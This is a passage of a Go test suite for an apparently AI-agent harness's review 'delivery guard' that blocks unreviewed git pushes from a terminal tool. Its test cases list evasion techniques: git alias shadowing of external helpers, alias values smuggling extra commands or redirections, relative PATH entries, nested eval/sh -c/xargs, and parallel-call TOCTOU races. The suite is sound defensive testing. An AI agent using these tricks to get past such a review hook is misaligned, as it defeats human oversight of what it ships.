func TestDeliveryGuardRound7AliasExternalAndTokenization(t *testing.T) {
	// 1. 87e4115f14b7: Externe git-<Subkommando>-Programme haben Vorrang vor Inline- und Config-Aliasen.
	t.Run("external git helper precedes inline and config alias", func(t *testing.T) {
		h, _, _ := setupPassingCommitReview(t, ModeEnforce)
		var termCalls atomic.Int32
		registerMockTerminalTool(h.toolsReg, &termCalls, nil)
		registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

		execPath := shellguard.QueryGitExecPath(context.Background(), h.repoDir)
		if execPath == "" {
			t.Fatal("git --exec-path lieferte kein Verzeichnis")
		}
		if _, err := os.Stat(filepath.Join(execPath, "git-remote-http")); err != nil {
			t.Fatalf("erwarte installierten Helper git-remote-http in %q: %v", execPath, err)
		}

		// Zusätzlich simuliertes git-lfs im PATH prüfen.
		binDir := t.TempDir()
		writeTestFile(t, filepath.Join(binDir, "git-lfs"), []byte("#!/bin/sh\nexit 0\n"), 0o755)
		t.Setenv("PATH", binDir+string(os.PathListSeparator)+os.Getenv("PATH"))

		runTestGit(t, h.repoDir, "config", "alias.remote-http", "version")
		runTestGit(t, h.repoDir, "config", "alias.wrapcfg", "remote-http")

		blockedCases := []struct {
			name string
			cmd  string
			want string
		}{
			{
				name: "inline alias shadowing installed remote-http helper",
				cmd:  "git -c alias.remote-http=version remote-http",
				want: "externes Git-Subkommando",
			},
			{
				name: "chained inline alias shadowing remote-http helper",
				cmd:  "echo hi && git -c alias.remote-http=version remote-http",
				want: "externes Git-Subkommando",
			},
			{
				name: "inline wrapper alias pointing to remote-http helper",
				cmd:  "git -c alias.wrap=remote-http wrap",
				want: "externes Git-Subkommando",
			},
			{
				name: "config alias shadowing installed remote-http helper",
				cmd:  "git remote-http",
				want: "externes Git-Subkommando",
			},
			{
				name: "config wrapper alias pointing to remote-http helper",
				cmd:  "git wrapcfg",
				want: "externes Git-Subkommando",
			},
			{
				name: "inline alias shadowing PATH git-lfs",
				cmd:  "git -c alias.lfs=status lfs push origin --all",
				want: "externes Git-Subkommando",
			},
			{
				name: "inline alias shadowing unlisted builtin annotate",
				cmd:  "git -c alias.annotate=status annotate",
				want: "Git-Subkommando",
			},
		}
		for _, tc := range blockedCases {
			t.Run(tc.name, func(t *testing.T) {
				before := termCalls.Load()
				res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": tc.cmd})
				if res.OK == nil || *res.OK || termCalls.Load() != before {
					t.Fatalf("%s (%q) hätte blockiert werden müssen: %+v", tc.name, tc.cmd, res)
				}
				if !strings.Contains(res.Text, tc.want) {
					t.Fatalf("%s (%q) Fehlermeldung %q enthält nicht %q", tc.name, tc.cmd, res.Text, tc.want)
				}
			})
		}
	})

	// 2. dc301154aa83: Git-kompatible Alias-Tokenisierung statt Shell-Redirection/Kommentar-Verlust.
	t.Run("git alias tokenization preserves redirection-like tokens and comments", func(t *testing.T) {
		h, _, _ := setupPassingCommitReview(t, ModeEnforce)
		var termCalls atomic.Int32
		registerMockTerminalTool(h.toolsReg, &termCalls, nil)
		registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

		// Ungeprüften Branch ">unreviewed" anlegen, danach wieder auf den geprüften Branch wechseln.
		curBranch := strings.TrimSpace(runTestGit(t, h.repoDir, "rev-parse", "--abbrev-ref", "HEAD"))
		runTestGit(t, h.repoDir, "checkout", "-b", ">unreviewed")
		writeTestFile(t, filepath.Join(h.repoDir, "unreviewed_alias_tok.go"), []byte("package main\n"), 0o644)
		runTestGit(t, h.repoDir, "add", "unreviewed_alias_tok.go")
		runTestGit(t, h.repoDir, "commit", "-m", "unreviewed branch >unreviewed")
		runTestGit(t, h.repoDir, "checkout", curBranch)

		runTestGit(t, h.repoDir, "config", "alias.redpush", "push origin HEAD >unreviewed")

		blockedCases := []struct {
			name string
			cmd  string
			want string
		}{
			{
				name: "inline alias with >unreviewed extra refspec",
				cmd:  `git -c 'alias.p=push origin HEAD >unreviewed' p`,
				want: "mehrere Ziel-Refs",
			},
			{
				name: "config alias with >unreviewed extra refspec",
				cmd:  "git redpush",
				want: "mehrere Ziel-Refs",
			},
			{
				name: "inline alias targeting >unreviewed directly",
				cmd:  `git -c 'alias.p=push origin >unreviewed' p`,
				want: "abgelehnt",
			},
			{
				name: "inline alias with >>unreviewed extra refspec",
				cmd:  `git -c 'alias.p=push origin HEAD >>unreviewed' p`,
				want: "mehrere Ziel-Refs",
			},
			{
				name: "inline alias with 2>/dev/null extra refspec",
				cmd:  `git -c 'alias.p=push origin HEAD 2>/dev/null' p`,
				want: "mehrere Ziel-Refs",
			},
			{
				name: "inline alias with <input extra refspec",
				cmd:  `git -c 'alias.p=push origin HEAD <input' p`,
				want: "mehrere Ziel-Refs",
			},
			{
				name: "inline alias with #comment extra refspec",
				cmd:  `git -c 'alias.p=push origin HEAD #unreviewed' p`,
				want: "mehrere Ziel-Refs",
			},
			{
				name: "inline alias with semicolon extra tokens",
				cmd:  `git -c 'alias.p=push origin HEAD ; echo ok' p`,
				want: "mehrere Ziel-Refs",
			},
			{
				name: "inline alias with pipe extra tokens",
				cmd:  `git -c 'alias.p=push origin HEAD | cat' p`,
				want: "mehrere Ziel-Refs",
			},
			{
				name: "inline alias with ampersand extra token",
				cmd:  `git -c 'alias.p=push origin HEAD &' p`,
				want: "mehrere Ziel-Refs",
			},
			{
				name: "inline alias with glued semicolon in refspec",
				cmd:  `git -c 'alias.p=push origin HEAD;unreviewed' p`,
				want: "abgelehnt",
			},
			{
				name: "inline alias with empty quoted refspec",
				cmd:  `git -c 'alias.p=push origin ""' p`,
				want: "leere Push-Refspec",
			},
			{
				name: "inline alias with extra empty quoted refspec",
				cmd:  `git -c 'alias.p=push origin HEAD ""' p`,
				want: "mehrere Ziel-Refs",
			},
			{
				name: "inline alias with unclosed quote",
				cmd:  `git -c 'alias.p=push origin "HEAD' p`,
				want: "nicht sicher aufgelöst",
			},
			{
				name: "inline alias with trailing backslash",
				cmd:  `git -c 'alias.p=push origin HEAD \' p`,
				want: "nicht sicher aufgelöst",
			},
			{
				name: "inline alias with escaped trailing space as subcommand",
				cmd:  `git -c 'alias.bad=status\ ' bad`,
				want: "unbekanntes Git-Subkommando",
			},
			{
				name: "inline alias with escaped trailing space does not match trimmed alias",
				cmd:  `git -c 'alias.status=status' -c 'alias.bad=status\ ' bad`,
				want: "unbekanntes Git-Subkommando",
			},
			{
				name: "inline alias with escaped leading space as subcommand",
				cmd:  `git -c 'alias.bad=\ status' bad`,
				want: "unbekanntes Git-Subkommando",
			},
			{
				name: "direct quoted subcommand with trailing space",
				cmd:  `git 'status '`,
				want: "unbekanntes Git-Subkommando",
			},
			{
				name: "inline alias with invalid config key underscore",
				cmd:  `git -c 'alias.foo_bar=status' foo_bar`,
				want: "ungültige git -c Alias-Definition",
			},
		}
		for _, tc := range blockedCases {
			t.Run(tc.name, func(t *testing.T) {
				before := termCalls.Load()
				res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": tc.cmd})
				if res.OK == nil || *res.OK || termCalls.Load() != before {
					t.Fatalf("%s (%q) hätte blockiert werden müssen: %+v", tc.name, tc.cmd, res)
				}
				if !strings.Contains(res.Text, tc.want) {
					t.Fatalf("%s (%q) Fehlermeldung %q enthält nicht %q", tc.name, tc.cmd, res.Text, tc.want)
				}
			})
		}

		// Korrekt zitierte Git-Aliase und äußere Shell-Umleitung auf geprüftem HEAD bleiben erlaubt.
		allowedCases := []string{
			`git -c 'alias.p=push origin "HEAD"' p`,
			`git -c "alias.p=push origin 'HEAD'" p`,
			`git -c 'alias.lg=log --pretty=format:"%h %s" -n 1' lg`,
			`git -c 'alias.p=push origin HEAD' p >/dev/null`,
		}
		for _, cmd := range allowedCases {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
			if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
				t.Fatalf("erlaubter Git-Alias %q hätte bestehen müssen: %+v", cmd, res)
			}
		}
	})
}

func TestDeliveryGuardRound8RelativePathTargetCwd(t *testing.T) {
	t.Setenv("CDPATH", "")

	gitBin, err := exec.LookPath("git")
	if err != nil {
		t.Fatalf("git im PATH nicht gefunden: %v", err)
	}
	safeBin := t.TempDir()
	if err := os.Symlink(gitBin, filepath.Join(safeBin, "git")); err != nil {
		t.Fatalf("Symlink für git anlegen: %v", err)
	}

	h, _, _ := setupPassingCommitReview(t, ModeEnforce)
	var termCalls atomic.Int32
	registerMockTerminalTool(h.toolsReg, &termCalls, nil)

	procCwd, err := os.Getwd()
	if err != nil {
		t.Fatalf("os.Getwd: %v", err)
	}

	evalPath := func(p string) string {
		if resolved, evalErr := filepath.EvalSymlinks(p); evalErr == nil && resolved != "" {
			return filepath.Clean(resolved)
		}
		return filepath.Clean(p)
	}

	// Session-0-Arbeitsverzeichnis abseits von Prozess-cwd und sauberem h.repoDir.
	sessionDir := t.TempDir()
	if evalPath(procCwd) == evalPath(sessionDir) {
		t.Fatalf("Prozess-cwd %q darf nicht dem Session-Verzeichnis entsprechen", procCwd)
	}

	// 1. Separates Ziel-Repo (für absolutes git -C und abweichendes Session-1-cwd)
	//    mit ausschließlich unter <targetRepo>/bin/git-lfs vorhandenem Helper.
	targetRepo := setupTempGitRepo(t)
	if evalPath(procCwd) == evalPath(targetRepo) {
		t.Fatalf("Prozess-cwd %q darf nicht dem Ziel-Repo entsprechen", procCwd)
	}
	if err := os.MkdirAll(filepath.Join(targetRepo, "bin"), 0o755); err != nil {
		t.Fatal(err)
	}
	targetLfsHelper := filepath.Join(evalPath(targetRepo), "bin", "git-lfs")
	writeTestFile(t, targetLfsHelper, []byte("#!/bin/sh\nexit 0\n"), 0o755)
	runTestGit(t, targetRepo, "config", "alias.lfs", "status")

	// 2. Relatives Unterverzeichnis "other" unterhalb von sessionDir
	//    mit ausschließlich unter other/bin/git-lfs vorhandenem Helper.
	otherDir := filepath.Join(sessionDir, "other")
	if err := os.MkdirAll(filepath.Join(otherDir, "bin"), 0o755); err != nil {
		t.Fatal(err)
	}
	runTestGit(t, otherDir, "init")
	otherLfsHelper := filepath.Join(evalPath(otherDir), "bin", "git-lfs")
	writeTestFile(t, otherLfsHelper, []byte("#!/bin/sh\nexit 0\n"), 0o755)
	runTestGit(t, otherDir, "config", "alias.lfs", "status")

	// Helper im Session-0-cwd für Gegenprobe mit git -C in ein Verzeichnis ohne diesen Helper.
	if err := os.MkdirAll(filepath.Join(sessionDir, "bin"), 0o755); err != nil {
		t.Fatal(err)
	}
	writeTestFile(t, filepath.Join(sessionDir, "bin", "git-onlyhere"), []byte("#!/bin/sh\nexit 0\n"), 0o755)
	cleanDir := t.TempDir()

	// Helper direkt in otherDir für leeren PATH-Eintrag (":<safeBin>" bedeutet ".").
	otherDotHelper := filepath.Join(evalPath(otherDir), "git-relhelper")
	writeTestFile(t, otherDotHelper, []byte("#!/bin/sh\nexit 0\n"), 0o755)

	registerStaticTerminalCwdHook(h.hooks, map[int]string{
		0: sessionDir,
		1: targetRepo,
	})

	execPath := shellguard.QueryGitExecPath(context.Background(), h.repoDir)
	lfsInExecPath := execPath != "" && shellguard.IsExecutableFile(filepath.Join(execPath, "git-lfs"))

	// Fall A: PATH=<safeBin>:./bin (analog zu PATH=/usr/bin:./bin).
	t.Run("relative PATH suffix ./bin checks effective target cwd", func(t *testing.T) {
		t.Setenv("PATH", safeBin+string(os.PathListSeparator)+"./bin")

		blockedCases := []struct {
			name       string
			session    int
			cmd        string
			want       string
			wantHelper string
		}{
			{
				name:       "git -C absolute targetRepo with inline alias.lfs=status",
				session:    0,
				cmd:        "git -C " + targetRepo + " -c alias.lfs=status lfs push origin --all",
				want:       "externes Git-Subkommando",
				wantHelper: targetLfsHelper,
			},
			{
				name:       "git -C relative other with inline alias.lfs=status",
				session:    0,
				cmd:        "git -C other -c alias.lfs=status lfs push origin --all",
				want:       "externes Git-Subkommando",
				wantHelper: otherLfsHelper,
			},
			{
				name:       "cd other && git inline alias.lfs=status",
				session:    0,
				cmd:        "cd other && git -c alias.lfs=status lfs push origin --all",
				want:       "externes Git-Subkommando",
				wantHelper: otherLfsHelper,
			},
			{
				name:       "env -C other git inline alias.lfs=status",
				session:    0,
				cmd:        "env -C other git -c alias.lfs=status lfs push origin --all",
				want:       "externes Git-Subkommando",
				wantHelper: otherLfsHelper,
			},
			{
				name:       "session cwd differs from process cwd without -C",
				session:    1,
				cmd:        "git -c alias.lfs=status lfs push origin --all",
				want:       "externes Git-Subkommando",
				wantHelper: targetLfsHelper,
			},
			{
				name:       "configured alias.lfs=status in targetRepo via git -C",
				session:    0,
				cmd:        "git -C " + targetRepo + " lfs push origin --all",
				want:       "externes Git-Subkommando",
				wantHelper: targetLfsHelper,
			},
			{
				name:       "configured alias.lfs=status in relative other via git -C",
				session:    0,
				cmd:        "git -C other lfs push origin --all",
				want:       "externes Git-Subkommando",
				wantHelper: otherLfsHelper,
			},
			{
				name:       "chained inline alias pointing to targetRepo git-lfs",
				session:    0,
				cmd:        "git -C " + targetRepo + " -c alias.wrap=lfs -c alias.lfs=status wrap push origin --all",
				want:       "externes Git-Subkommando",
				wantHelper: targetLfsHelper,
			},
			{
				name:    "nested eval with relative PATH fails closed",
				session: 0,
				cmd:     `eval "git -C other -c alias.relhelper=status relhelper push origin --all"`,
				want:    "eval",
			},
			{
				name:    "nested sh -c with relative PATH fails closed",
				session: 0,
				cmd:     `sh -c "git -C other -c alias.relhelper=status relhelper push origin --all"`,
				want:    "sh -c",
			},
			{
				name:    "nested xargs with relative PATH fails closed",
				session: 0,
				cmd:     "echo origin | xargs git -C other -c alias.relhelper=status relhelper",
				want:    "xargs",
			},
		}

		for _, tc := range blockedCases {
			t.Run(tc.name, func(t *testing.T) {
				before := termCalls.Load()
				res := invokeTerminalTool(t, h.toolsReg, map[string]any{
					"session": tc.session,
					"command": tc.cmd,
				})
				if res.OK == nil || *res.OK || termCalls.Load() != before {
					t.Fatalf("%s (%q) hätte blockiert werden müssen: %+v", tc.name, tc.cmd, res)
				}
				if !strings.Contains(res.Text, tc.want) {
					t.Fatalf("%s (%q) Fehlermeldung %q enthält nicht %q", tc.name, tc.cmd, res.Text, tc.want)
				}
				if tc.wantHelper != "" && !lfsInExecPath && !strings.Contains(res.Text, tc.wantHelper) {
					t.Fatalf("%s (%q) Fehlermeldung %q referenziert nicht erwarteten Helper %q", tc.name, tc.cmd, res.Text, tc.wantHelper)
				}
			})
		}

		// Harmlose Inline-Aliase ohne passenden Helper im effektiven Zielverzeichnis bleiben erlaubt.
		allowedCases := []struct {
			session int
			cmd     string
		}{
			{session: 0, cmd: "git -C " + targetRepo + " -c alias.st=status st"},
			{session: 0, cmd: "git -C other -c alias.st=status st"},
			{session: 0, cmd: "git -C " + cleanDir + " -c alias.onlyhere=status onlyhere"},
			{session: 0, cmd: "git -C " + h.repoDir + " -c alias.p=push p origin HEAD"},
		}
		for _, tc := range allowedCases {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{
				"session": tc.session,
				"command": tc.cmd,
			})
			if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
				t.Fatalf("erlaubter Befehl %q (session=%d) hätte bestehen müssen: %+v", tc.cmd, tc.session, res)
			}
		}
	})

	// Fall B: PATH=bin:<safeBin> (unpräfixter relativer Eintrag am Anfang von PATH).
	t.Run("relative PATH prefix bin checks effective target cwd", func(t *testing.T) {
		t.Setenv("PATH", "bin"+string(os.PathListSeparator)+safeBin)

		for _, tc := range []struct {
			name       string
			session    int
			cmd        string
			wantHelper string
		}{
			{
				name:       "git -C other inline alias.lfs=status",
				session:    0,
				cmd:        "git -C other -c alias.lfs=status lfs push origin --all",
				wantHelper: otherLfsHelper,
			},
			{
				name:       "git -C other configured alias.lfs=status",
				session:    0,
				cmd:        "git -C other lfs push origin --all",
				wantHelper: otherLfsHelper,
			},
			{
				name:       "session cwd targetRepo inline alias.lfs=status",
				session:    1,
				cmd:        "git -c alias.lfs=status lfs push origin --all",
				wantHelper: targetLfsHelper,
			},
		} {
			t.Run(tc.name, func(t *testing.T) {
				before := termCalls.Load()
				res := invokeTerminalTool(t, h.toolsReg, map[string]any{
					"session": tc.session,
					"command": tc.cmd,
				})
				if res.OK == nil || *res.OK || termCalls.Load() != before {
					t.Fatalf("%s (%q) hätte blockiert werden müssen: %+v", tc.name, tc.cmd, res)
				}
				if !strings.Contains(res.Text, "externes Git-Subkommando") {
					t.Fatalf("%s (%q) Fehlermeldung %q enthält nicht %q", tc.name, tc.cmd, res.Text, "externes Git-Subkommando")
				}
				if !lfsInExecPath && !strings.Contains(res.Text, tc.wantHelper) {
					t.Fatalf("%s (%q) Fehlermeldung %q referenziert nicht erwarteten Helper %q", tc.name, tc.cmd, res.Text, tc.wantHelper)
				}
			})
		}
	})

	// Fall C: Leerer PATH-Eintrag (":<safeBin>" entspricht "." im Zielverzeichnis).
	t.Run("empty PATH entry checks effective target cwd", func(t *testing.T) {
		t.Setenv("PATH", string(os.PathListSeparator)+safeBin)

		before := termCalls.Load()
		cmd := "git -C other -c alias.relhelper=status relhelper push origin --all"
		res := invokeTerminalTool(t, h.toolsReg, map[string]any{
			"session": 0,
			"command": cmd,
		})
		if res.OK == nil || *res.OK || termCalls.Load() != before {
			t.Fatalf("%q hätte bei leerem PATH-Eintrag blockiert werden müssen: %+v", cmd, res)
		}
		if !strings.Contains(res.Text, "externes Git-Subkommando") || !strings.Contains(res.Text, otherDotHelper) {
			t.Fatalf("%q Fehlermeldung %q erwartet externes Git-Subkommando und %q", cmd, res.Text, otherDotHelper)
		}
	})
}

func TestDeliveryGuardInvalidConfigModePrecedence(t *testing.T) {
	t.Run("mode off mit unbekanntem Schlüssel blockiert terminal nicht", func(t *testing.T) {
		h := newReviewPluginHarness(t, map[string]any{
			"review": map[string]any{
				"mode":            "off",
				"unbekannterKey1": true,
			},
		}, nil)
		var termCalls atomic.Int32
		registerMockTerminalTool(h.toolsReg, &termCalls, nil)
		registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

		for _, cmd := range []string{"echo hi", "git push origin main"} {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
			if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
				t.Fatalf("mode=off mit unbekanntem Schlüssel darf %q nicht blockieren: %+v", cmd, res)
			}
		}
	})

	t.Run("mode assist und Default-Modus mit fehlerhafter Nebenoption blockieren terminal nicht", func(t *testing.T) {
		for _, tc := range []struct {
			name   string
			review map[string]any
		}{
			{
				name:   "explizit assist",
				review: map[string]any{"mode": "assist", "recordDir": "ungueltig"},
			},
			{
				name:   "default assist ohne mode",
				review: map[string]any{"unbekannterKey2": 123},
			},
		} {
			t.Run(tc.name, func(t *testing.T) {
				h := newReviewPluginHarness(t, map[string]any{
					"review": tc.review,
				}, nil)
				var termCalls atomic.Int32
				registerMockTerminalTool(h.toolsReg, &termCalls, nil)
				registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

				for _, cmd := range []string{"echo hi", "git push origin main"} {
					before := termCalls.Load()
					res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
					if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
						t.Fatalf("%s darf %q nicht blockieren: %+v", tc.name, cmd, res)
					}
				}
			})
		}
	})

	t.Run("mode enforce mit fehlerhafter Nebenoption blockiert, aber S0LITE_REVIEW_MODE=off und /review mode off heben Blockade auf", func(t *testing.T) {
		h := newReviewPluginHarness(t, map[string]any{
			"review": map[string]any{
				"mode":            "enforce",
				"unbekannterKey3": true,
			},
		}, nil)
		var termCalls atomic.Int32
		registerMockTerminalTool(h.toolsReg, &termCalls, nil)
		registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

		// Ohne Override greift fail-closed Blockade im Modus enforce.
		resBlocked := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "echo hi"})
		if resBlocked.OK == nil || *resBlocked.OK || termCalls.Load() != 0 {
			t.Fatalf("mode=enforce mit ungültiger Nebenoption muss fail-closed blockieren: %+v", resBlocked)
		}
		if !strings.Contains(resBlocked.Text, "Review-Konfiguration ungültig") {
			t.Fatalf("unerwartete Fehlermeldung: %q", resBlocked.Text)
		}

		// S0LITE_REVIEW_MODE=off setzt den Modus eindeutig auf off und gibt terminal frei.
		t.Setenv(EnvReviewMode, ModeOff)
		resEnvOff := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "echo hi"})
		if resEnvOff.OK == nil || !*resEnvOff.OK || termCalls.Load() != 1 {
			t.Fatalf("S0LITE_REVIEW_MODE=off muss terminal freigeben: %+v", resEnvOff)
		}

		// Bei S0LITE_REVIEW_MODE=enforce kann /review mode off per Laufzeitmodus freigeben.
		t.Setenv(EnvReviewMode, ModeEnforce)
		resEnvEnforce := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "echo hi"})
		if resEnvEnforce.OK == nil || *resEnvEnforce.OK || termCalls.Load() != 1 {
			t.Fatalf("S0LITE_REVIEW_MODE=enforce mit ungültiger Config muss blockieren: %+v", resEnvEnforce)
		}
		if code, err := h.cmds.Run(context.Background(), "/review mode off"); err != nil || code != 0 {
			t.Fatalf("/review mode off fehlgeschlagen: (%d, %v)", code, err)
		}
		resRuntimeOff := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "echo hi"})
		if resRuntimeOff.OK == nil || !*resRuntimeOff.OK || termCalls.Load() != 2 {
			t.Fatalf("/review mode off (Laufzeitmodus) muss terminal freigeben: %+v", resRuntimeOff)
		}
	})

	t.Run("nicht bestimmbarer Modus blockiert weiterhin fail-closed", func(t *testing.T) {
		for _, tc := range []struct {
			name   string
			review any
		}{
			{name: "ungueltiger review.mode", review: map[string]any{"mode": "strict"}},
			{name: "review kein Objekt", review: "enforce"},
		} {
			t.Run(tc.name, func(t *testing.T) {
				h := newReviewPluginHarness(t, map[string]any{
					"review": tc.review,
				}, nil)
				var termCalls atomic.Int32
				registerMockTerminalTool(h.toolsReg, &termCalls, nil)

				res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "echo hi"})
				if res.OK == nil || *res.OK || termCalls.Load() != 0 {
					t.Fatalf("%s hätte fail-closed blockieren müssen: %+v", tc.name, res)
				}
				if !strings.Contains(res.Text, "Review-Konfiguration ungültig") {
					t.Fatalf("%s unerwartete Fehlermeldung: %q", tc.name, res.Text)
				}
			})
		}
	})
}

func TestDeliveryGuardParallelAndBackgroundTOCTOU(t *testing.T) {
	t.Run("paralleler Tool-Batch über tools.group blockiert Delivery fail-closed", func(t *testing.T) {
		h, _, _ := setupPassingCommitReview(t, ModeEnforce)
		var termCalls atomic.Int32
		registerMockTerminalTool(h.toolsReg, &termCalls, nil)
		registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

		otherRepo := setupTempGitRepo(t)
		cdRaw, err := json.Marshal(map[string]any{"command": "cd " + otherRepo})
		if err != nil {
			t.Fatal(err)
		}
		pushRaw, err := json.Marshal(map[string]any{"command": "git push origin HEAD"})
		if err != nil {
			t.Fatal(err)
		}

		if _, err := h.hooks.InvokeContext(context.Background(), "tools.group", nil, 2); err != nil {
			t.Fatalf("tools.group Hook Fehler: %v", err)
		}

		var resCd, resPush tools.Result
		var wg sync.WaitGroup
		wg.Add(2)
		go func() {
			defer wg.Done()
			resCd = h.toolsReg.Run(context.Background(), llm.ToolCall{
				ID:   "tc_cd",
				Type: "function",
				Function: llm.ToolCallFunction{
					Name:      "terminal",
					Arguments: string(cdRaw),
				},
			})
		}()
		go func() {
			defer wg.Done()
			resPush = h.toolsReg.Run(context.Background(), llm.ToolCall{
				ID:   "tc_push",
				Type: "function",
				Function: llm.ToolCallFunction{
					Name:      "terminal",
					Arguments: string(pushRaw),
				},
			})
		}()
		wg.Wait()
		_ = resCd

		if resPush.OK == nil || *resPush.OK {
			t.Fatalf("git push im parallelen Tool-Batch hätte blockiert werden müssen: %+v", resPush)
		}
		if !strings.Contains(resPush.Text, "TOCTOU") {
			t.Fatalf("Fehlermeldung %q enthält keinen TOCTOU-Hinweis", resPush.Text)
		}

		// Nach Abschluss des Batches besteht ein einzelner sequenzieller git push wieder.
		before := termCalls.Load()
		resSingle := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push origin HEAD"})
		if resSingle.OK == nil || !*resSingle.OK || termCalls.Load() != before+1 {
			t.Fatalf("sequenzieller git push nach Batch-Ende hätte bestehen müssen: %+v", resSingle)
		}
	})

	t.Run("laufender anderer tools.invoke-Aufruf blockiert parallele Delivery", func(t *testing.T) {
		h, _, _ := setupPassingCommitReview(t, ModeEnforce)
		registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

		startedCh := make(chan struct{})
		releaseCh := make(chan struct{})
		var releaseOnce sync.Once
		release := func() { releaseOnce.Do(func() { close(releaseCh) }) }
		defer release()

		var pushCalls atomic.Int32
		h.toolsReg.Register(tools.Tool{
			Name:        "terminal",
			Description: "blocking mock terminal",
			Run: func(_ context.Context, args map[string]any) (tools.Result, error) {
				cmd, _ := args["command"].(string)
				if cmd == "slow-other" {
					close(startedCh)
					<-releaseCh
					return tools.Result{Text: "other-done", OK: new(true)}, nil
				}
				if strings.Contains(cmd, "git push") {
					pushCalls.Add(1)
				}
				return tools.Result{Text: "ok", OK: new(true)}, nil
			},
		})

		otherRaw, err := json.Marshal(map[string]any{"command": "slow-other"})
		if err != nil {
			t.Fatal(err)
		}
		doneOther := make(chan tools.Result, 1)
		go func() {
			doneOther <- h.toolsReg.Run(context.Background(), llm.ToolCall{
				ID:   "tc_other",
				Type: "function",
				Function: llm.ToolCallFunction{
					Name:      "terminal",
					Arguments: string(otherRaw),
				},
			})
		}()

		select {
		case <-startedCh:
		case <-time.After(2 * time.Second):
			t.Fatal("paralleler slow-other Aufruf startete nicht rechtzeitig")
		}

		resPush := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push origin HEAD"})
		if resPush.OK == nil || *resPush.OK || pushCalls.Load() != 0 {
			t.Fatalf("git push während laufendem tools.invoke hätte blockiert werden müssen: %+v", resPush)
		}
		if !strings.Contains(resPush.Text, "TOCTOU") {
			t.Fatalf("Fehlermeldung %q enthält keinen TOCTOU-Hinweis", resPush.Text)
		}

		release()
		<-doneOther

		resAfter := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push origin HEAD"})
		if resAfter.OK == nil || !*resAfter.OK || pushCalls.Load() != 1 {
			t.Fatalf("git push nach Abschluss von slow-other hätte bestehen müssen: %+v", resAfter)
		}
	})

	t.Run("paralleler terminal-Aufruf während laufender Delivery wird blockiert", func(t *testing.T) {
		h, _, _ := setupPassingCommitReview(t, ModeEnforce)
		registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

		delivStarted := make(chan struct{})
		delivRelease := make(chan struct{})
		var releaseOnce sync.Once
		release := func() { releaseOnce.Do(func() { close(delivRelease) }) }
		defer release()

		var cdCalls atomic.Int32
		h.toolsReg.Register(tools.Tool{
			Name:        "terminal",
			Description: "blocking delivery mock terminal",
			Run: func(_ context.Context, args map[string]any) (tools.Result, error) {
				cmd, _ := args["command"].(string)
				if strings.Contains(cmd, "git push") {
					close(delivStarted)
					<-delivRelease
					return tools.Result{Text: "push-done", OK: new(true)}, nil
				}
				cdCalls.Add(1)
				return tools.Result{Text: "ok", OK: new(true)}, nil
			},
		})

		pushRaw, err := json.Marshal(map[string]any{"command": "git push origin HEAD"})
		if err != nil {
			t.Fatal(err)
		}
		donePush := make(chan tools.Result, 1)
		go func() {
			donePush <- h.toolsReg.Run(context.Background(), llm.ToolCall{
				ID:   "tc_push_active",
				Type: "function",
				Function: llm.ToolCallFunction{
					Name:      "terminal",
					Arguments: string(pushRaw),
				},
			})
		}()

		select {
		case <-delivStarted:
		case <-time.After(2 * time.Second):
			t.Fatal("Delivery-Aufruf startete nicht rechtzeitig")
		}

		resConcurrentCd := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "cd /tmp"})
		if resConcurrentCd.OK == nil || *resConcurrentCd.OK || cdCalls.Load() != 0 {
			t.Fatalf("paralleler terminal-Aufruf während laufender Delivery hätte blockiert werden müssen: %+v", resConcurrentCd)
		}
		if !strings.Contains(resConcurrentCd.Text, "laufenden Delivery") {
			t.Fatalf("unerwartete Fehlermeldung: %q", resConcurrentCd.Text)
		}

		release()
		resPushDone := <-donePush
		if resPushDone.OK == nil || !*resPushDone.OK {
			t.Fatalf("laufender git push hätte bestehen müssen: %+v", resPushDone)
		}

		resNormalAfter := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "echo ok"})
		if resNormalAfter.OK == nil || !*resNormalAfter.OK || cdCalls.Load() != 1 {
			t.Fatalf("terminal-Aufruf nach Delivery-Ende hätte bestehen müssen: %+v", resNormalAfter)
		}
	})

	t.Run("aktive Background-Terminal-Session blockiert Delivery bis zum Ende", func(t *testing.T) {
		h, _, _ := setupPassingCommitReview(t, ModeEnforce)

		mgr := terminal.NewManager(h.hooks, h.ui)
		mgr.SetDir(h.repoDir)
		times := terminal.DefaultTimes()
		times.Grace = 50 * time.Millisecond
		mgr.SetTimes(times)
		defer mgr.CloseAll()

		h.plugins.RegisterBundled(terminal.Plugin(mgr, h.ui))
		if err := h.kernel.Configure(nil); err != nil {
			t.Fatalf("kernel.Configure nach terminal-Registrierung: %v", err)
		}

		var termCalls atomic.Int32
		registerMockTerminalTool(h.toolsReg, &termCalls, nil)

		bgRes := mgr.Execute(context.Background(), terminal.Request{
			Session:    1,
			Command:    "sleep 0.5",
			Background: true,
		})
		if bgRes.OK != nil || bgRes.Output != terminal.BackgroundRunningMessage {
			t.Fatalf("Background-Session nicht gestartet: %#v", bgRes)
		}
